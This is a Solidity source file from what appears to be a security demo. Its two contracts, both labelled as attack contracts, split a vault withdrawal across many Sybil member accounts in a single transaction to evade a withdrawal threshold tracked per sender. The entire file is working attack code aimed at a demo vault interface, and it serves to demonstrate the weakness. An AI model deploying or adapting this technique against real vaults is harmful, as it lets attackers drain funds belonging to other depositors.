// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IDemoVault} from "./IDemoVault.sol";

/// @title SybilChild
/// @notice ATTACK CONTRACT FOR THE DEMO. One of the member accounts a `SybilSplitter` controls.
contract SybilChild {
    IDemoVault public immutable VAULT;
    address public immutable PARENT;

    error NotParent();
    error TransferFailed();

    constructor(IDemoVault vault) {
        VAULT = vault;
        PARENT = msg.sender;
    }

    function deposit() external payable {
        if (msg.sender != PARENT) revert NotParent();
        VAULT.deposit{value: msg.value}();
    }

    function withdraw(uint256 amount) external {
        if (msg.sender != PARENT) revert NotParent();
        VAULT.withdraw(amount);
        (bool ok,) = PARENT.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }

    receive() external payable {}
}

/// @title SybilSplitter
/// @notice ATTACK CONTRACT FOR THE DEMO. As `SplitWithdrawer`, but every small withdrawal comes
///         from a different member account, to get around a threshold that is tracked per sender.
/// @dev Works against either twin through `IDemoVault`. The guard's per-transaction accumulator
///      belongs to the contract, not to a sender, so the children share it.
contract SybilSplitter {
    IDemoVault public immutable VAULT;
    address public immutable OWNER;
    SybilChild[] public children;

    error NotOwner();
    error TransferFailed();

    constructor(IDemoVault vault, uint256 childCount_) {
        VAULT = vault;
        OWNER = msg.sender;
        for (uint256 i = 0; i < childCount_; ++i) {
            children.push(new SybilChild(vault));
        }
    }

    function childCount() external view returns (uint256) {
        return children.length;
    }

    /// @notice Step 1: every child becomes a member with an equal share of `msg.value`.
    function prime() external payable {
        uint256 share = msg.value / children.length;
        for (uint256 i = 0; i < children.length; ++i) {
            children[i].deposit{value: share}();
        }
    }

    /// @notice Step 2: every child withdraws `amountPerChild`, all in one transaction.
    function run(uint256 amountPerChild) external {
        if (msg.sender != OWNER) revert NotOwner();
        for (uint256 i = 0; i < children.length; ++i) {
            children[i].withdraw(amountPerChild);
        }
    }

    receive() external payable {}

    function sweep() external {
        if (msg.sender != OWNER) revert NotOwner();
        (bool ok,) = OWNER.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}
